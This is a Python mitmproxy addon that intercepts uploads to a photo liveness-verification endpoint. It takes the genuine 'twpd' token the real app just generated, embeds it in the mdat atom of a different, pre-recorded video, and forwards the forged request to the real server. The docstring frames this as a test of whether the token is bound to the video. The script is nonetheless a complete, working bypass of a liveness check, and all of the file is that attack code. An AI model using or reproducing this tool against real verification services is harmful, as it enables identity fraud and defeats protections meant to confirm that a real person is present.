"""
mitmproxy addon: intercepts a live /api/photo/liveness/v2 request, extracts the
GENUINE twpd box the real app just generated (fresh, not-yet-consumed), and
re-embeds that same genuine twpd into a DIFFERENT video file before forwarding
to the real server. Tests whether twpd is bound to the video content or not.

Load with: mitmweb -s twpd_swap.py
"""

import struct

SUBSTITUTE_VIDEO_PATH = r"C:\Users\SystemX\Downloads\IMG_2947.mp4"


def iter_top_level_atoms(video):
    off = 0
    n = len(video)
    while off + 8 <= n:
        size32 = int.from_bytes(video[off:off + 4], "big")
        fourcc = video[off + 4:off + 8]
        if size32 == 1:
            if off + 16 > n:
                break
            size = int.from_bytes(video[off + 8:off + 16], "big")
            header_len = 16
        elif size32 == 0:
            size = n - off
            header_len = 8
        else:
            size = size32
            header_len = 8
        if size < header_len or off + size > n:
            break
        yield off, header_len, size, fourcc
        off += size


def embed_in_mdat(video, twpd):
    def be32(v):
        return struct.pack(">I", v)

    for off, header_len, size, fourcc in iter_top_level_atoms(video):
        if fourcc == b"mdat":
            new_size = size + len(twpd)
            insert_at = off + size
            if header_len == 16:
                new_header = be32(1) + b"mdat" + struct.pack(">Q", new_size)
            else:
                if new_size > 0xFFFFFFFF:
                    new_header = be32(1) + b"mdat" + struct.pack(">Q", new_size + 8)
                else:
                    new_header = be32(new_size) + b"mdat"
            return (
                video[:off] + new_header + video[off + header_len:insert_at]
                + twpd + video[insert_at:]
            ), True
    return video, False


def find_genuine_twpd(mp4):
    found = None
    for off, header_len, size, fourcc in iter_top_level_atoms(mp4):
        if fourcc == b"wide" and mp4[off + header_len + 4:off + header_len + 8] == b"twpd":
            found = mp4[off:off + size]
    return found


def request(flow):
    if "liveness/v2" not in flow.request.path:
        return
    ctype = flow.request.headers.get("content-type", "")
    if "multipart/form-data" not in ctype or "boundary=" not in ctype:
        return
    boundary = ctype.split("boundary=", 1)[1].strip()

    body = flow.request.raw_content
    idx = body.find(b"\r\n\r\n")
    if idx == -1:
        print("[twpd_swap] no multipart header end found, passing through")
        return
    header_part = body[:idx]
    rest = body[idx + 4:]
    closing = f"\r\n--{boundary}--\r\n".encode()
    if not rest.endswith(closing):
        print("[twpd_swap] unexpected multipart trailer, passing through")
        return
    mp4 = rest[:-len(closing)]

    twpd = find_genuine_twpd(mp4)
    if twpd is None:
        print("[twpd_swap] no genuine twpd found in live request, passing through unmodified")
        return

    print(f"[twpd_swap] found genuine twpd ({len(twpd)} bytes), swapping video")
    substitute = open(SUBSTITUTE_VIDEO_PATH, "rb").read()
    new_mp4, found = embed_in_mdat(substitute, twpd)
    if not found:
        print("[twpd_swap] substitute video has no mdat box, aborting swap")
        return

    new_body = header_part + b"\r\n\r\n" + new_mp4 + closing
    flow.request.raw_content = new_body
    flow.request.headers["content-length"] = str(len(new_body))
    print(f"[twpd_swap] swapped body: {len(body)} -> {len(new_body)} bytes, forwarding to real server")
